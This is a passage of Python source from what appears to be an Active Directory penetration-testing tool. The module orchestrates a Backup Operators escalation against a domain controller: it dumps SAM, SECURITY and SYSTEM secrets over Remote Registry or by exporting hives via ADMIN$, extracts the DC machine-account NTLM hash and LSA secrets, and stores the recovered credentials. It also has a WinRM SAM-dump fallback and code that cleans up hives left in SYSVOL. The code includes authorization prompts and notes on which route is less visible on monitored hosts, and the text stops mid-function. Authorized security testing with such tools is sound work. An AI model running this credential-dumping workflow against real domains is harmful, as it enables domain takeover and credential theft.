"""Backup Operators escalation via NetExec backup_operator module."""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

import sys
import re
from dataclasses import dataclass
from datetime import datetime, timezone
from typing import Any

from rich.prompt import Confirm

from adscan_internal import print_error, print_info_debug, print_warning
from adscan_internal.rich_output import (
    mark_sensitive,
    print_panel,
    print_system_change_warning,
)
from adscan_internal import telemetry
from adscan_internal.cli.ace_step_execution import set_last_execution_outcome
from adscan_internal.services.attack_graph_runtime_service import (
    update_active_step_status,
)
from adscan_internal.services.attack_graph_service import (
    load_attack_graph,
    resolve_domain_node_record_for_domain,
    update_edge_status_by_labels,
)
from adscan_core.rich_output import print_exception

_EMPTY_NTLM_HASH = "31d6cfe0d16ae931b73c59d7e0c089c0"
_MACHINE_HASH_RE = re.compile(
    r"(?:^|\s)(?:[A-Za-z0-9_.-]+\\)?([A-Za-z0-9_.-]+\$):"
    r"([0-9a-fA-F]{32}):([0-9a-fA-F]{32})(?:::|$)"
)
_HOSTNAME_RE = re.compile(r"\\(name:([A-Za-z0-9_.-]+)\\)", re.IGNORECASE)
_SYSVOL_ARTIFACT_RE = re.compile(
    r"\\\\[\\w\\.-]+\\\\SYSVOL\\\\(SAM|SYSTEM|SECURITY)", re.IGNORECASE
)
_SYSVOL_FILES = (
    "C:\\\\Windows\\\\sysvol\\\\sysvol\\\\SAM",
    "C:\\\\Windows\\\\sysvol\\\\sysvol\\\\SYSTEM",
    "C:\\\\Windows\\\\sysvol\\\\sysvol\\\\SECURITY",
)

_SYSVOL_SHARE_FILES = ("SAM", "SYSTEM", "SECURITY")
_BACKUP_OPS_RELATION = "backup_operator"
_BACKUP_OPS_GROUP_LABEL = "Backup Operators"
_BACKUP_OPS_GRAPH_RELATION = "BackupOperatorEscalation"


def _extract_dc_hostname(output: str) -> str | None:
    match = _HOSTNAME_RE.search(output)
    if match:
        return match.group(2).strip()
    return None


def _extract_machine_nt_hash(output: str, dc_hostname: str | None = None) -> str | None:
    expected_machine_account = (
        f"{str(dc_hostname).strip().upper()}$" if dc_hostname else None
    )
    fallback_nt_hash: str | None = None
    for line in output.splitlines():
        match = _MACHINE_HASH_RE.search(line)
        if match:
            account_name = match.group(1).strip().upper()
            nt_hash = match.group(3).strip()
            if not nt_hash or nt_hash.lower() == _EMPTY_NTLM_HASH:
                print_info_debug(
                    "[backup-ops] Ignoring empty machine NTLM hash candidate "
                    f"for {mark_sensitive(account_name, 'user')}."
                )
                continue
            print_info_debug(
                "[backup-ops] Machine NTLM candidate detected: "
                f"account={mark_sensitive(account_name, 'user')}"
            )
            if expected_machine_account and account_name == expected_machine_account:
                print_info_debug(
                    "[backup-ops] Selected machine NTLM candidate matching parsed DC hostname."
                )
                return nt_hash
            if fallback_nt_hash is None:
                fallback_nt_hash = nt_hash
    if fallback_nt_hash and expected_machine_account:
        print_info_debug(
            "[backup-ops] No machine NTLM candidate matched parsed DC hostname; "
            "using first non-empty machine account hash as fallback."
        )
    elif not fallback_nt_hash:
        print_info_debug(
            "[backup-ops] No non-empty machine NTLM hash candidates were found in module output."
        )
    return fallback_nt_hash


def _should_mark_sysvol_cleanup(output: str) -> bool:
    return bool(_SYSVOL_ARTIFACT_RE.search(output or ""))


def _mark_sysvol_cleanup_pending(
    shell: Any, *, domain: str, pdc: str, hostname: str | None
) -> None:
    if not hasattr(shell, "domains_data") or not isinstance(shell.domains_data, dict):
        return
    domain_entry = shell.domains_data.get(domain)
    if not isinstance(domain_entry, dict):
        return
    domain_entry["backup_ops_sysvol_cleanup_pending"] = {
        "pdc": pdc,
        "hostname": hostname,
        "paths": list(_SYSVOL_FILES),
    }
    shell.domains_data[domain] = domain_entry
    marked_domain = mark_sensitive(domain, "domain")
    print_info_debug(
        f"[backup-ops] SYSVOL cleanup marked as pending for {marked_domain}."
    )
    if hasattr(shell, "save_workspace_data"):
        try:
            shell.save_workspace_data()  # type: ignore[attr-defined]
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error("Failed to persist SYSVOL cleanup state.")


def _mark_backup_ops_attempted(
    shell: Any, *, domain: str, username: str, pdc: str, hostname: str | None
) -> None:
    if not hasattr(shell, "domains_data") or not isinstance(shell.domains_data, dict):
        return
    domain_entry = shell.domains_data.get(domain)
    if not isinstance(domain_entry, dict):
        return
    domain_entry["backup_ops_attempted"] = {
        "username": username,
        "pdc": pdc,
        "hostname": hostname,
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }
    shell.domains_data[domain] = domain_entry
    marked_domain = mark_sensitive(domain, "domain")
    marked_user = mark_sensitive(username, "user")
    print_info_debug(
        "[backup-ops] Escalation attempt recorded for "
        f"{marked_domain} (user={marked_user})."
    )
    if hasattr(shell, "save_workspace_data"):
        try:
            shell.save_workspace_data()  # type: ignore[attr-defined]
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error("Failed to persist Backup Operators attempt state.")


def _mark_backup_ops_success(
    shell: Any, *, domain: str, username: str, pdc: str, hostname: str | None
) -> None:
    if not hasattr(shell, "domains_data") or not isinstance(shell.domains_data, dict):
        return
    domain_entry = shell.domains_data.get(domain)
    if not isinstance(domain_entry, dict):
        return
    domain_entry["backup_ops_success"] = {
        "username": username,
        "pdc": pdc,
        "hostname": hostname,
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }
    shell.domains_data[domain] = domain_entry
    marked_domain = mark_sensitive(domain, "domain")
    marked_user = mark_sensitive(username, "user")
    print_info_debug(
        "[backup-ops] Escalation success recorded for "
        f"{marked_domain} (user={marked_user})."
    )
    if hasattr(shell, "save_workspace_data"):
        try:
            shell.save_workspace_data()  # type: ignore[attr-defined]
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error("Failed to persist Backup Operators success state.")


def _registry_read_outcome_line(result, *, sam_label: str, lsa_label: str) -> str:
    """Describe what the read actually did, by the route it actually took.

    The line said "Hives downloaded" whichever route ran, which stopped being
    true once the inline read became the primary path: on a successful inline
    read nothing is saved, nothing is downloaded and nothing is deleted. An
    operator deciding whether an engagement left a trace reads this line, and
    on a monitored host the difference between "a hive was written to the DC
    and removed" and "no file was created" is the whole question.
    """
    counts = f"{sam_label}  |  {lsa_label}"
    method = str(getattr(result, "source_method", "") or "").strip().lower()
    if method == "savekey":
        return f"Hives exported and downloaded  ·  {counts}"
    if method == "inline":
        return f"Secrets read in place, no hive written  ·  {counts}"
    # Neither route is recorded, so neither is claimed. "No hive written" is a
    # statement about the engagement's footprint and an operator may act on
    # it, so it is asserted only when the result says which backend ran.
    return f"Secrets recovered  ·  {counts}"


@dataclass(frozen=True)
class _BackupOpsTarget:
    """The controller this escalation acts against, and how it was chosen.

    ``label`` is the graph label of the edge's target, which the status updates
    key on. ``connect_ip`` is what the SMB session dials and ``spn_hostname``
    what the Kerberos ticket names: an IP in an SPN fails auth, so the two stay
    separate. ``selection_reason`` records WHY this controller was used, so a
    later reader can tell the graph's pinned choice from a live fallback.
    """

    label: str
    connect_ip: str
    spn_hostname: str
    selection_reason: str
    pinned_by_step: bool


def _graph_node_entry_for_label(
    graph: dict[str, Any], label: str
) -> tuple[str, dict[str, Any]] | None:
    """Return ``(node_id, node)`` for the node denoting *label*, or ``None``.

    Compares on the host/account part of a ``NAME@REALM`` label, case-folded, so
    a step's target label resolves to the node the graph derived it from. Walks
    nodes in sorted id order, so the answer is deterministic.
    """
    wanted = str(label or "").strip().split("@", 1)[0].strip().lower()
    if not wanted:
        return None
    nodes = graph.get("nodes")
    if not isinstance(nodes, dict):
        return None
    for node_id, node in sorted(nodes.items(), key=lambda item: str(item[0])):
        if not isinstance(node, dict):
            continue
        props = (
            node.get("properties") if isinstance(node.get("properties"), dict) else {}
        )
        for candidate in (
            node.get("label"),
            props.get("name"),
            props.get("samaccountname"),
            props.get("dnshostname"),
        ):
            token = str(candidate or "").strip().split("@", 1)[0].strip().lower()
            if token and token == wanted:
                return str(node_id), node
    return None


def _graph_node_for_label(graph: dict[str, Any], label: str) -> dict[str, Any] | None:
    """Return the node denoting *label*, or ``None``."""
    entry = _graph_node_entry_for_label(graph, label)
    return entry[1] if entry else None


def _backup_ops_edge_target_label(shell: Any, domain: str) -> str:
    """Return the label the escalation edge currently points at.

    Read from the GRAPH rather than assumed, because the target is a property of
    the derivation and not of this executor: a graph collected by an earlier
    version points the edge at the domain object, a current one pins the
    controller. Degrades to the domain label, which is what the pre-pin graphs
    carry.
    """
    graph = load_attack_graph(shell, domain)
    nodes = graph.get("nodes") if isinstance(graph.get("nodes"), dict) else {}
    group_norm = _BACKUP_OPS_GROUP_LABEL.strip().lower()
    if isinstance(nodes, dict):
        for edge in graph.get("edges") or []:
            if not isinstance(edge, dict):
                continue
            if str(edge.get("relation") or "").strip() != _BACKUP_OPS_GRAPH_RELATION:
                continue
            source = nodes.get(str(edge.get("from") or "").strip())
            source_label = (
                str(source.get("label") or source.get("name") or "").strip()
                if isinstance(source, dict)
                else ""
            )
            if source_label.split("@", 1)[0].strip().lower() != group_norm:
                continue
            target = nodes.get(str(edge.get("to") or "").strip())
            target_label = (
                str(target.get("label") or target.get("name") or "").strip()
                if isinstance(target, dict)
                else ""
            )
            if target_label:
                return target_label
    domain_record = resolve_domain_node_record_for_domain(shell, domain, graph=graph)
    return str(
        domain_record.get("label") or domain_record.get("name") or domain
    ).strip()


def _resolve_backup_ops_target(
    shell: Any, *, domain: str, step_target_label: str | None
) -> _BackupOpsTarget | None:
    """Resolve the controller to act against, obeying the step's pinned target.

    The GRAPH decides which controller this step is about: it pinned one
    deterministically when the path was built, which is the only way the
    displayed chain and the executed action can agree. So the step's target is
    read, never re-chosen here. Reachability is then resolved live through the
    SSOT ``select_reachable_dc_ip`` on the port this operation actually uses
    (445, for the remote-registry pipe), so a pinned controller that is down
    does not fail a step another controller would have served — and the
    controller actually exercised is written back onto the step by the caller.

    Returns ``None`` only when the domain records no controller at all.
    """
    from adscan_internal.models.domain import (
        resolve_dc_ip,
        resolve_domain_controllers,
    )
    from adscan_internal.services.dns_discovery_service import select_reachable_dc_ip

    domains_data = getattr(shell, "domains_data", None)
    domain_data = (
        domains_data.get(domain, {}) if isinstance(domains_data, dict) else {}
    )
    if not isinstance(domain_data, dict):
        domain_data = {}

    graph = load_attack_graph(shell, domain)
    pinned_node = (
        _graph_node_for_label(graph, step_target_label) if step_target_label else None
    )
    pinned_is_computer = (
        isinstance(pinned_node, dict)
        and str(pinned_node.get("kind") or "").strip().lower() == "computer"
    )
    pinned_props = (
        pinned_node.get("properties")
        if pinned_is_computer and isinstance(pinned_node.get("properties"), dict)
        else {}
    )

    recorded_ip = resolve_dc_ip(domain_data) or ""
    dc_set = resolve_domain_controllers(domain_data)
    spn_hostname = (
        str(pinned_props.get("dnshostname") or "").strip()
        or dc_set.primary_fqdn
        or str(domain_data.get("pdc_hostname") or "").strip()
    )

    provided: list[str | None] = [str(pinned_props.get("ip_address") or "").strip() or None]
    provided.append(recorded_ip or None)
    for record in dc_set.dcs:
        provided.extend(record.aliases)

    dns_candidates: list[str] = []
    if spn_hostname and "." in spn_hostname:
        try:
            dns_service = shell._get_dns_discovery_service()  # noqa: SLF001
            dns_candidates = dns_service.resolve_ipv4_addresses_robust(
                spn_hostname, resolver=recorded_ip or None
            )
        except Exception as exc:  # noqa: BLE001 — resolution is an enrichment
            print_exception(exception=exc)
            dns_candidates = []

    try:
        selection = select_reachable_dc_ip(
            reachability_host=shell,
            dns_candidates=dns_candidates,
            provided_ips=provided,
            # 445: this escalation drives the remote-registry pipe over SMB, so
            # the generic 389/88 DC-liveness set would answer a question this
            # operation never asks.
            probe_ports=(445,),
        )
        connect_ip = selection.selected_ip or recorded_ip
        reason = selection.reason
    except Exception as exc:  # noqa: BLE001 — never fail the step over the probe
        print_exception(exception=exc)
        connect_ip = recorded_ip
        reason = "probe_unavailable"

    if not connect_ip:
        return None

    return _BackupOpsTarget(
        label=str(step_target_label or "").strip()
        or _backup_ops_edge_target_label(shell, domain),
        connect_ip=connect_ip,
        spn_hostname=spn_hostname,
        selection_reason=reason,
        pinned_by_step=pinned_is_computer,
    )


def _backup_ops_target_notes(target: _BackupOpsTarget) -> dict[str, object]:
    """Return the write-back notes naming the controller actually exercised.

    The graph pins a controller deterministically before anything runs; this is
    the other half of that contract. Recording the address dialled AND the reason
    it was chosen means a re-render shows the controller that answered rather
    than the one the graph pinned, and a later reader can tell a pinned choice
    from a live fallback without re-probing anything.
    """
    return {
        "action": _BACKUP_OPS_GRAPH_RELATION,
        "exercised_target": target.label,
        "exercised_dc_ip": target.connect_ip,
        "dc_selection_reason": target.selection_reason,
        "target_pinned_by_step": target.pinned_by_step,
    }


def read_backup_ops_exercised_notes(shell: Any, *, domain: str) -> dict[str, object]:
    """Return the exercised-controller fields recorded on the escalation edge.

    The executor writes the controller it actually dialled (and why) onto the
    edge; this reads those fields back so the attack STEP can carry the same
    record. Keeping one writer and reading from it means the step and the edge
    can never name different controllers. Best-effort: an unreadable graph
    returns ``{}`` and the step simply carries no provenance.
    """
    keys = ("exercised_target", "exercised_dc_ip", "dc_selection_reason")
    try:
        graph = load_attack_graph(shell, domain)
        for edge in graph.get("edges") or []:
            if not isinstance(edge, dict):
                continue
            if str(edge.get("relation") or "").strip() != _BACKUP_OPS_GRAPH_RELATION:
                continue
            notes = edge.get("notes")
            if not isinstance(notes, dict):
                continue
            carried = {key: notes[key] for key in keys if notes.get(key)}
            if carried:
                return carried
    except Exception as exc:  # noqa: BLE001 — provenance is an enrichment
        print_exception(exception=exc)
    return {}


def _update_backup_ops_da_edge(
    shell: Any,
    *,
    domain: str,
    status: str,
    notes: dict[str, object] | None = None,
    target_label: str | None = None,
) -> None:
    to_label = str(target_label or "").strip() or _backup_ops_edge_target_label(
        shell, domain
    )
    update_edge_status_by_labels(
        shell,
        domain,
        from_label=_BACKUP_OPS_GROUP_LABEL,
        relation=_BACKUP_OPS_GRAPH_RELATION,
        to_label=to_label,
        status=status,
        notes=notes,
    )


def record_backup_ops_discovered(shell: Any, *, domain: str, username: str) -> None:
    _update_backup_ops_da_edge(
        shell,
        domain=domain,
        status="discovered",
        notes={"action": _BACKUP_OPS_GRAPH_RELATION},
    )


def _clear_sysvol_cleanup_pending(shell: Any, *, domain: str) -> None:
    if not hasattr(shell, "domains_data") or not isinstance(shell.domains_data, dict):
        return
    domain_entry = shell.domains_data.get(domain)
    if not isinstance(domain_entry, dict):
        return
    if "backup_ops_sysvol_cleanup_pending" not in domain_entry:
        return
    domain_entry.pop("backup_ops_sysvol_cleanup_pending", None)
    shell.domains_data[domain] = domain_entry
    marked_domain = mark_sensitive(domain, "domain")
    print_info_debug(f"[backup-ops] SYSVOL cleanup cleared for {marked_domain}.")
    if hasattr(shell, "save_workspace_data"):
        try:
            shell.save_workspace_data()  # type: ignore[attr-defined]
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error("Failed to persist SYSVOL cleanup state.")


def _build_backup_ops_smb_config(
    *, pdc_ip: str, pdc_hostname: str, domain: str, username: str, password: str
) -> Any:
    """Build the SMBConfig for the SYSVOL cleanup, mirroring the RRP dump path."""
    from adscan_internal.services.smb_transport import SMBConfig

    is_hash = len(password) == 32 and all(
        c in "0123456789abcdef" for c in password.lower()
    )
    return SMBConfig(
        target_ip=pdc_ip,
        target_hostname=pdc_hostname or None,
        domain=domain,
        auth_domain=domain,
        username=username,
        password=None if is_hash else password,
        nt_hash=password if is_hash else None,
        kdc_ip=pdc_ip,
        use_kerberos=False,
    )


async def _native_sysvol_hive_scan(
    smb_config: Any, *, pdc: str, delete: bool
) -> list[str]:
    """List (and optionally delete) SAM/SYSTEM/SECURITY hives at the SYSVOL root.

    Native replacement for the nxc SMB ``dir``/``del`` exec + share listing:
    enumerates the SYSVOL share root via ``SMBDirectory.list_r`` and, when
    ``delete`` is set, removes each hive via ``delete_unc_file`` then re-lists to
    verify. Returns the hive names STILL present (empty list = clean).
    """
    from aiosmb.commons.interfaces.directory import SMBDirectory

    from adscan_internal.services.smb_transport import (
        delete_unc_file,
        smb_machine_for,
    )

    unc_root = f"\\\\{pdc}\\SYSVOL"

    async def _present(connection: Any) -> list[str]:
        found: list[str] = []
        root = SMBDirectory.from_uncpath(unc_root)
        async for path, otype, err in root.list_r(connection, depth=1):
            if err is not None or otype != "file":
                continue
            name = str(path.fullpath).replace("/", "\\").split("\\")[-1]
            if name.upper() in _SYSVOL_SHARE_FILES:
                found.append(name)
        return found

    async with smb_machine_for(smb_config) as machine:
        connection = machine.connection
        present = await _present(connection)
        if not delete:
            return present
        for name in present:
            try:
                await delete_unc_file(machine, f"{unc_root}\\{name}")
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        return await _present(connection)


def handle_backup_ops_sysvol_cleanup(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    if not hasattr(shell, "domains_data") or not isinstance(shell.domains_data, dict):
        return
    domain_entry = shell.domains_data.get(domain)
    if not isinstance(domain_entry, dict):
        return
    if not (
        domain_entry.get("backup_ops_attempted")
        or domain_entry.get("backup_ops_success")
        or domain_entry.get("backup_ops_sysvol_cleanup_pending")
    ):
        return
    pending = domain_entry.get("backup_ops_sysvol_cleanup_pending")
    pdc = (pending or {}).get("pdc") if isinstance(pending, dict) else None
    hostname = (pending or {}).get("hostname") if isinstance(pending, dict) else None
    pdc = pdc or domain_entry.get("pdc")
    hostname = hostname or domain_entry.get("pdc_hostname")
    if not pdc:
        return

    marked_domain = mark_sensitive(domain, "domain")
    marked_host = mark_sensitive(str(hostname or pdc), "hostname")
    from adscan_internal.services.async_bridge import run_async_sync

    smb_config = _build_backup_ops_smb_config(
        pdc_ip=str(pdc),
        pdc_hostname=str(hostname or ""),
        domain=domain,
        username=username,
        password=password,
    )
    sysvol_files = run_async_sync(
        _native_sysvol_hive_scan(smb_config, pdc=str(pdc), delete=False)
    )
    if not sysvol_files:
        _clear_sysvol_cleanup_pending(shell, domain=domain)
        return

    print_panel(
        "\n".join(
            [
                "⚠️  SYSVOL cleanup required",
                f"Domain: {marked_domain}",
                f"Host: {marked_host}",
                "Detected SAM/SYSTEM/SECURITY in SYSVOL.",
                "These files are readable by all domain users until removed.",
            ]
        ),
        title="[bold yellow]Critical Cleanup[/bold yellow]",
        border_style="yellow",
        expand=False,
    )
    if not _prompt_events.ask_as("backup_operators_escalation.handle_backup_ops_sysvol_cleanup.remove_sysvol_artifacts", Confirm.ask)("Remove SYSVOL artifacts now?", default=True):
        print_warning(
            "SYSVOL cleanup skipped. Please remove SAM/SYSTEM/SECURITY from SYSVOL manually."
        )
        return

    # Native SMB delete of the SYSVOL hives + re-list verification (no exec).
    remaining = run_async_sync(
        _native_sysvol_hive_scan(smb_config, pdc=str(pdc), delete=True)
    )
    if remaining:
        print_warning(
            "SYSVOL artifacts still present after cleanup attempt. "
            "Please remove them manually."
        )
        print_info_debug(
            "[backup-ops] SYSVOL cleanup verification found remaining files: "
            + ", ".join(remaining)
        )
        print_panel(
            "\n".join(
                [
                    "❗ SYSVOL cleanup failed",
                    f"Domain: {marked_domain}",
                    f"Host: {marked_host}",
                    "Sensitive hives are still present in SYSVOL.",
                    "Stop now and clean them manually to avoid exposure.",
                ]
            ),
            title="[bold red]Cleanup Required[/bold red]",
            border_style="red",
            expand=False,
        )
        if _prompt_events.ask_as("backup_operators_escalation.handle_backup_ops_sysvol_cleanup.stop_execution_clean_sysvol", Confirm.ask)(
            "Stop execution now to clean SYSVOL manually?",
            default=True,
        ):
            print_warning("Stopping execution for manual SYSVOL cleanup.")
            sys.exit(1)
        return

    _clear_sysvol_cleanup_pending(shell, domain=domain)
    print_panel(
        "\n".join(
            [
                "✅ SYSVOL cleanup completed",
                f"Domain: {marked_domain}",
                f"Host: {marked_host}",
                "SAM/SYSTEM/SECURITY removed from SYSVOL.",
            ]
        ),
        title="[bold green]Cleanup Complete[/bold green]",
        border_style="green",
        expand=False,
    )


def _fallback_winrm_dump(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    host: str,
) -> None:
    marked_domain = mark_sensitive(domain, "domain")
    marked_host = mark_sensitive(host, "hostname")
    winrm_log = f"domains/{domain}/winrm/dump_{host}_sam.txt"
    marked_log = mark_sensitive(winrm_log, "path")
    print_panel(
        "\n".join(
            [
                "⚠️  SMB module did not yield a usable DC hash",
                f"Fallback: WinRM SAM dump on {marked_host}",
                f"Log file: {marked_log}",
            ]
        ),
        title="[bold yellow]Backup Operators Fallback[/bold yellow]",
        border_style="yellow",
        expand=False,
    )
    print_info_debug(f"[backup-ops] WinRM fallback log path: {marked_log}")
    print_warning(
        "Backup Operators SMB module failed. Falling back to WinRM SAM dump on "
        f"{marked_host} in {marked_domain}."
    )
    try:
        shell.dump_sam_winrm(domain, username, password, host)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error("Backup Operators WinRM fallback failed.")


def offer_backup_operators_escalation(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    target_label: str | None = None,
) -> bool:
    """Backup Operators escalation via native async RRP (no netexec).

    Uses NativeDumpService.backup_operator_dump() which opens HKLM\\SAM,
    HKLM\\SECURITY and HKLM\\SYSTEM with REG_OPTION_BACKUP_RESTORE flags,
    downloads the hives via ADMIN$, and parses them in-process.

    Args:
        target_label: The attack step's own target, when this runs as a step.
            The graph pinned that controller when the path was built, so it is
            OBEYED rather than re-chosen here — one decision, taken once, which
            is what makes the displayed chain and the executed action agree.
            ``None`` (the standalone offer) falls back to the domain's recorded
            controller. Either way reachability is resolved live through
            ``select_reachable_dc_ip``, and the controller actually exercised is
            recorded on the edge.

    Returns True if we extracted a usable DC machine account hash.
    """
    import tempfile

    from adscan_internal.services.async_bridge import run_async_sync
    from adscan_internal.services.exploitation.native_dump_service import NativeDumpService
    from adscan_internal.services.exploitation.dump_display import DumpDisplay, CredentialType
    from adscan_internal.services.smb_transport import SMBConfig

    try:
        target = _resolve_backup_ops_target(
            shell, domain=domain, step_target_label=target_label
        )
        if target is None:
            print_error(
                "Backup Operators escalation requires a reachable domain controller."
            )
            update_active_step_status(shell, domain=domain, status="failed",
                                      notes={"reason": "missing_pdc"})
            return False
        pdc_ip: str = target.connect_ip
        pdc_hostname: str | None = target.spn_hostname or None
        edge_target_label = target.label
        print_info_debug(
            "[backup-ops] Controller resolved: "
            f"target={mark_sensitive(edge_target_label, 'hostname')} "
            f"connect={mark_sensitive(pdc_ip, 'ip')} "
            f"reason={target.selection_reason} pinned={target.pinned_by_step}"
        )

        marked_domain = mark_sensitive(domain, "domain")
        marked_pdc = mark_sensitive(pdc_ip, "ip")

        # ── UX header ────────────────────────────────────────────────────────
        display = DumpDisplay()
        display.operation_header(
            "Backup Operators (native RRP)", pdc_hostname or pdc_ip, phases=3
        )

        # ── Operator confirmation (non-auto mode) ─────────────────────────
        if not getattr(shell, "auto", False):
            print_system_change_warning(
                title="[bold yellow]Backup Operators Warning[/bold yellow]",
                summary=(
                    f"Reads SAM/SECURITY/SYSTEM secrets from {marked_pdc} "
                    f"({marked_domain}) over Remote Registry using "
                    "SeBackupPrivilege."
                ),
                planned_changes=[
                    "Reads the values over the already-open \\pipe\\winreg handle: "
                    "no hive is written to disk and no key DACL is modified.",
                    "Only if that read is denied, falls back to exporting the "
                    "hives to C:\\Windows\\Temp, downloading them over ADMIN$ "
                    "and deleting them immediately after.",
                    "Parses DC machine account hash ($MACHINE.ACC) from LSA secrets.",
                ],
                impact_notes=[
                    "The primary read leaves no file behind, so there is nothing "
                    "on disk for an endpoint product to find.",
                    "The fallback does write the three hives to Windows\\Temp, "
                    "which is the louder route and the one worth weighing on a "
                    "monitored host.",
                    "RemoteRegistry service is started if not running.",
                ],
                cleanup_notes=[
                    "Nothing to clean up after the primary read: it creates no file.",
                    "A hive written by the fallback is deleted automatically over "
                    "SMB after download.",
                    "RemoteRegistry is left running — stop it manually if needed.",
                ],
                authorization_note=(
                    "Only proceed if explicitly authorized to read DC registry hives."
                ),
            )
            if not _prompt_events.ask_as("backup_operators_escalation.offer_backup_operators_escalation", Confirm.ask)("Proceed with Backup Operators escalation?", default=False):
                print_warning("Backup Operators escalation skipped by user.")
                _update_backup_ops_da_edge(shell, domain=domain, status="discovered",
                                           target_label=edge_target_label,
                                           notes={"action": _BACKUP_OPS_GRAPH_RELATION,
                                                  "skipped": True})
                return False

        # ── State tracking ────────────────────────────────────────────────
        _mark_backup_ops_attempted(shell, domain=domain, username=username,
                                   pdc=pdc_ip, hostname=pdc_hostname)
        _update_backup_ops_da_edge(
            shell,
            domain=domain,
            status="attempted",
            target_label=edge_target_label,
            notes=_backup_ops_target_notes(target),
        )
        update_active_step_status(shell, domain=domain, status="attempted",
                                  notes={"action": "backup_operator"})

        # ── DA selection for S4U2Self elevation ──────────────────────────
        # S4U2Self only applies when the incoming credential is the DC's OWN
        # machine account (e.g. DC01$ targeting DC01, not svc_backup, not
        # WEB01$ targeting DC01, not gMSA accounts that also end in "$").
        from adscan_internal.services.exploitation.machine_account_elevation import (
            is_dc_machine_account,
        )
        elevation_target_user: str | None = None
        if is_dc_machine_account(username, pdc_hostname) and not getattr(shell, "auto", False):
            from adscan_internal.cli.privileged_target_selection import (
                resolve_privileged_target_user,
            )
            elevation_target_user = resolve_privileged_target_user(
                shell,
                domain=domain,
                purpose="S4U2Self impersonation via DC machine account",
                require_domain_admin=True,
                exclude_protected_users=True,
                exclude_not_delegated=True,
            )

        # ── Build SMBConfig ───────────────────────────────────────────────
        is_hash = len(password) == 32 and all(c in "0123456789abcdef" for c in password.lower())
        smb_config = SMBConfig(
            target_ip=pdc_ip,
            target_hostname=pdc_hostname,
            domain=domain,
            auth_domain=domain,
            username=username,
            password=None if is_hash else password,
            nt_hash=password if is_hash else None,
            kdc_ip=pdc_ip,
            use_kerberos=False,
        )

        # ── Phase 1: save & download hives ───────────────────────────────
        display.phase_start(1, 3, f"Reading SAM / SECURITY / SYSTEM from {marked_pdc}")
        with tempfile.TemporaryDirectory(prefix="adscan-backupops-") as tmp:
            result = run_async_sync(
                NativeDumpService().backup_operator_dump(
                    smb_config, workspace_dir=tmp, notifier=display,
                    target_user=elevation_target_user,
                )
            )

        if not result.success:
            display.phase_error(f"Hive dump failed: {result.error or 'unknown error'}")
            _update_backup_ops_da_edge(shell, domain=domain, status="failed",
                                       target_label=edge_target_label,
                                       notes={"reason": "dump_failed",
                                              **_backup_ops_target_notes(target)})
            update_active_step_status(shell, domain=domain, status="failed",
                                      notes={"reason": "dump_failed"})
            return False

        display.phase_success(
            _registry_read_outcome_line(
                result,
                sam_label=f"SAM: {len(result.sam_hashes)} accounts",
                lsa_label=f"LSA: {len(result.lsa_secrets)} secrets",
            )
        )

        # ── Phase 2: stream parsed credentials ───────────────────────────
        display.phase_start(2, 3, "Parsing credentials")
        display.start_credential_stream(f"Backup Operators — {marked_domain}")

        for sam in result.sam_hashes:
            if sam.nt_hash and sam.nt_hash != _EMPTY_NTLM_HASH:
                display.stream_credential(CredentialType.SAM, sam.username, sam.nt_hash)

        machine_nt_hash = result.machine_account_nt_hash
        # The DC named itself over the remote registry during the dump. That
        # beats the workspace's record of it, and beats the "DC" placeholder,
        # which would file the hash under an account that does not exist.
        dc_hostname_final = str(
            result.computer_name or pdc_hostname or "DC"
        ).split(".")[0]
        if machine_nt_hash:
            dc_acct = f"{dc_hostname_final.upper()}$"
            display.stream_credential(CredentialType.LSA, dc_acct,
                                      machine_nt_hash, extras="[DC machine account]")

        for secret in result.lsa_secrets:
            if secret.plaintext and secret.name != "$MACHINE.ACC":
                display.stream_credential(CredentialType.LSA, secret.name,
                                          secret.plaintext[:32])

        display.stop_credential_stream()
        display.phase_success("Credential extraction complete")

        # ── Phase 3: persist & escalate ──────────────────────────────────
        display.phase_start(3, 3, "Persisting machine account hash")

        if not machine_nt_hash:
            display.phase_warning(
                "No DC machine account hash in LSA secrets — "
                "escalation incomplete (SAM hashes saved if any)"
            )
            # Still persist any SAM hashes found
            for sam in result.sam_hashes:
                if sam.nt_hash and sam.nt_hash != _EMPTY_NTLM_HASH:
                    shell.add_credential(domain, sam.username, sam.nt_hash,
                                         prompt_for_user_privs_after=False,
                                         credential_origin="backup_operators")
            _update_backup_ops_da_edge(shell, domain=domain, status="failed",
                                       target_label=edge_target_label,
                                       notes={"reason": "no_machine_hash",
                                              **_backup_ops_target_notes(target)})
            update_active_step_status(shell, domain=domain, status="failed",
                                      notes={"reason": "no_machine_hash"})
            return False

        machine_account = f"{dc_hostname_final.upper()}$"

        _mark_backup_ops_success(shell, domain=domain, username=username,
                                 pdc=pdc_ip, hostname=dc_hostname_final)
        _update_backup_ops_da_edge(
            shell,
            domain=domain,
            status="success",
            target_label=edge_target_label,
            notes=_backup_ops_target_notes(target),
        )
        update_active_step_status(shell, domain=domain, status="success",
                                  notes={"action": "backup_operator"})

        # Summary panel
        display.summary(
            {CredentialType.SAM: len(result.sam_hashes),
             CredentialType.LSA: len(result.lsa_secrets)},
            total=len(result.sam_hashes) + (1 if machine_nt_hash else 0),
            host=pdc_hostname or pdc_ip,
            elapsed=0.0,
        )

        # Persist all recovered credentials.
        # SAM hashes (DC local Administrator, etc.) are saved first without
        # prompting so they land in the store before the machine account
        # escalation prompt fires.
        for sam in result.sam_hashes:
            if sam.nt_hash and sam.nt_hash != _EMPTY_NTLM_HASH:
                shell.add_credential(domain, sam.username, sam.nt_hash,
                                     prompt_for_user_privs_after=False,
                                     credential_origin="backup_operators")

        # LSA service-account plaintext passwords (e.g. DPAPI_SYSTEM excluded
        # since they're not usable credentials on their own).
